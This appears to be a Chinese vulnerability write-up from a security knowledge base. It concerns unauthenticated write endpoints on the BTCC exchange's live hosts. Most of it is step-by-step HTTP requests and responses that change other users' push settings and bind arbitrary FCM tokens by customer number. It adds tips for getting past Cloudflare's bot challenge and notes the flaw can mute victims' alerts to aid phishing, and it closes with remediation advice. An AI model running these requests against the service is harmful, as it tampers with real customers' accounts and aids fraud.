# BTCC /public/msgPush/updateMsgTypeStatus + /public/fireBase/collectToken 零鉴权写口

## 结论

BTCC 消息中心（后端 `com.gwghk.push.management.controller.ManagementApiController`，请求模型
`com.gwghk.push.common.model.PushFirebaseUpdateInfo`）把「推送管理面」直接挂在 `/public` 前缀下，
**不校验任何 token / Cookie / 登录态，服务端从请求体里的 `customerNo` 取身份**：

| 写口 | 方法 | 效果 |
|---|---|---|
| `/public/msgPush/updateMsgTypeStatus` | POST | 按 body `customerNo` 改写该用户某类消息的推送开关，**回读可见、持久化** |
| `/public/fireBase/collectToken` | POST | 无凭据提交任意 `fcmToken` + 指定任意 `customerNo`，服务端返回成功（绑定效果无读回接口，属推断） |

两个入口同一 Spring 后端：`mis.btuserlog.com`（前置 Cloudflare Managed Challenge）与
`www.btcc.com`（同路径**裸 curl 可用，无需任何自定义头**）。

回读面 `m.btuserlog.com/msg/msgUnReadCount` 同样匿名可用，因此可做「读基线 → 写 → 回读 → 复原」的闭环。

## 影响边界（重要，不要夸大）

只有 `frontManage=Y` 的**用户可配置类型**能被翻转，实测：

- 可改：`NEWS`、`STRATEGY`、`PRICE`、`OPERATE`（Y→N 后回读确认为 N）
- 改不动（强制安全通知，服务端仍回 `code=0` 但回读不变）：`NOTICE`、`TRADE`、`ACCOUNT`、`ASSET`
- 自造不存在的 `customerNo`：同样回 `code=0`，但无行可改

因此「可抑制强平 / 提现等安全通知」的说法**不成立**，正确表述是「可静默关闭受害者的行情、策略、
运营类推送」，可用于降低受害者对异常行情的感知、配合社工/钓鱼。

## 前置

1. 目标 443 可达。
2. 零凭据：不需要账号、Cookie、token（`token` 字段传空串或随机串都一样）。
3. `mis.btuserlog.com` 需带浏览器客户端提示头以通过 Cloudflare Managed Challenge
   （`sec-ch-ua` / `sec-ch-ua-mobile` / `sec-ch-ua-platform` / `sec-fetch-site|mode|dest` /
   `accept-language` + 常见 UA）。**这只是边缘人机校验绕过，不是业务凭据**。
   优先用 `www.btcc.com`，裸 curl 即可。
4. 执行机有系统/TUN 代理时加 `--noproxy '*'`，避免代理改写报文。
5. 串行 ≥4s/请求。**只对自己控制的账号做写入**，写完必须复原。

## 复现步骤

### 0) 阴性对照（证明请求到达应用层、路由可分叉）

```http
POST /public/msgPush/zzq5884rand HTTP/2
Host: mis.btuserlog.com
Content-Type: application/json

{}
```
→ `HTTP/2 404`，Spring 默认 404 JSON（`{"timestamp":...,"status":404,"error":"Not Found","path":"/public/msgPush/zzq5884rand"}`）。

### 1) 基线读（拿到当前状态 + body md5）

```http
POST /msg/msgUnReadCount HTTP/2
Host: m.btuserlog.com
Content-Type: application/json

{"platForm":"android","appVersion":"8998","appKey":"","lang":"en","typeId":"157","customerNo":"<CUSTOMER_NO>"}
```
→ `HTTP/2 200`，约 2.4KB，`data` 中是各消息类型的 `status`（`Y`/`N`，含 `frontManage` 标记）。
记录各 typeCode 的 status 与整包 md5。

### 2) 缺少参数的基线（判"这不是鉴权失败"）

```http
POST /public/msgPush/updateMsgTypeStatus HTTP/2
Host: mis.btuserlog.com
Content-Type: application/json

{}
```
→ `HTTP/2 400`，`{"timestamp":...,"status":400,"error":"Bad Request","message":"","path":"/public/msgPush/updateMsgTypeStatus"}`

这是**字段绑定失败式 400**，不是 `10005` / 未登录 / 权限错误 —— 说明该端点没有登录态前置校验。

### 3) 写：关闭某类推送

```http
POST /public/msgPush/updateMsgTypeStatus HTTP/2
Host: www.btcc.com
Content-Type: application/json

{"platForm":"android","appVersion":"8998","customerNo":"<CUSTOMER_NO>","token":"","appKey":"","lang":"en","typeCode":"STRATEGY","status":"N"}
```
→ `HTTP/2 200`，49B：
```json
{"code":"0","msg":"成功","data":null,"ok":true}
```

`token` 传空串、`appKey` 传空串均可。换成随机 token 同样成功（`PRICE` 类型实测），说明 token 值不校验。

### 4) 回读验证（这一步才证明"真的改了"）

重跑步骤 1 的 `msgUnReadCount`：目标 `typeCode` 的 `status` 由 `Y` → `N`。

- 写 `STRATEGY=N` + 空 token → 回读 N ✅
- 写 `PRICE=N` + 随机 token → 回读 N ✅
- 写 `OPERATE=N` 走 `www.btcc.com` 裸 curl → 回读 N ✅
- 写 `ACCOUNT=N` / `NOTICE=N` / `TRADE=N`，或自造 customerNo → 200 成功但回读**不变**（frontManage=N，无行可改）

### 5) 复原（必做）

把改过的每个 typeCode 写回 `"status":"Y"`，再回读：整包 md5 应与步骤 1 逐字节相同
（实测 md5 `4876db918533b2e274f1b7ce5d96ea40` 完全复原，排除读接口缓存的假象）。

### 6) 第二个写口：FCM 设备 token

```http
POST /public/fireBase/collectToken HTTP/2
Host: mis.btuserlog.com
Content-Type: application/json

{}
```
→ `HTTP/2 200`，服务端自己列表必填项：
```json
{"code":"-1","msg":"param is wrong:langmust not be empty;fcmTokenmust not be empty;appVersionmust not be empty","data":null,"ok":false}
```
**`customerNo` 不在必填项里，也没有属主校验。**

带自造 `customerNo` + 随机 `fcmToken`：
```http
POST /public/fireBase/collectToken HTTP/2
Host: mis.btuserlog.com
Content-Type: application/json

{"platForm":"android","appVersion":"8998","customerNo":"<CUSTOMER_NO>","lang":"en","fcmToken":"<random-fcm-token>","appInstanceId":"<random-instance>","appKey":""}
```
→ `HTTP/2 200`：
```json
{"code":"0","msg":null,"data":1795227712823,"ok":true}
```

`data` 是服务端时间戳，代表登记成功。**没有读回接口，所以"确实绑定到了指定用户"属推断**
（除非后续找到可回读的绑定列表）。

### 7) 顺带的信息泄露（旁证，可作指纹）

无 body POST `collectToken` 时 Spring 把异常原文返回：
```
org.springframework.http.converter.HttpMessageNotReadableException: Required request body is missing:
public java.lang.Object com.gwghk.push.management.controller.ManagementApiController.collectToken(
com.gwghk.push.common.model.PushFirebaseUpdateInfo,org.springframework.validation.BindingResult)
```
可直接拿到控制器/模型的完整类名，用于确认这是推送管理面而非匿名公开业务。

## 判据速查

| 现象 | 含义 |
|---|---|
| `200 {"code":"0","msg":"成功","data":null,"ok":true}` | 写口无鉴权，返回成功 |
| `400 {"timestamp":...,"status":400,"error":"Bad Request"}` | 字段绑定失败式 400，**不是**鉴权拦截 |
| `404` Spring JSON | 随机路径，路由不存在（阴性对照） |
| `code:-1 msg:"param is wrong:..."` | 服务端自报必填项，可用于摸参数契约 |
| 回读 status 未变 | 该 typeCode 是 frontManage=N 的强制类型，或 customerNo 不存在 |

## 失败/假阴性常见原因

- `403` + `cf-mitigated: challenge` → 缺浏览器客户端提示头；**换 `www.btcc.com` 同路径**。
- 只看到 `code=0` 就下结论 → 必须回读，`code=0` 对不存在的 customerNo 也一样返回。
- 用 `NOTICE`/`TRADE`/`ACCOUNT` 验证 → 永远不变，会误判"接口无效"；改用 `NEWS`/`STRATEGY`/`PRICE`/`OPERATE`。
- 返回 `10005` / 未登录 / 权限错误 → 已补鉴权，不成立（当前版本没有）。
- 走本地代理导致头被改写 → `--noproxy '*'` 复核。

## 关联

同命名空间另有匿名读面：`GET /public/msgPush/msgDetailInfo/{id}`（连续整数 id 读全站私人通知）、
`POST /public/msgPush/page`、`POST /public/msgPush/readMessage`，见知识库条目
`btcc-mis-msgpush-msgdetailinfo-anon-idor-id-enum`。本条是**写面**，两者互补：
读面拿用户画像与 id，写面改状态。

## 修复建议

`/public/**` 下的 push management 接口必须从会话/签名的 token 取 `customerNo`，
禁止采信请求体自报值；对 `collectToken` 校验 fcmToken 与当前登录用户的属主关系并限制单用户
token 数量；给整个 `/public/msgPush/*`、`/public/fireBase/*` 加统一鉴权与速率限制；
关闭 Spring 异常原文回显（`server.error.include-message` 类配置）。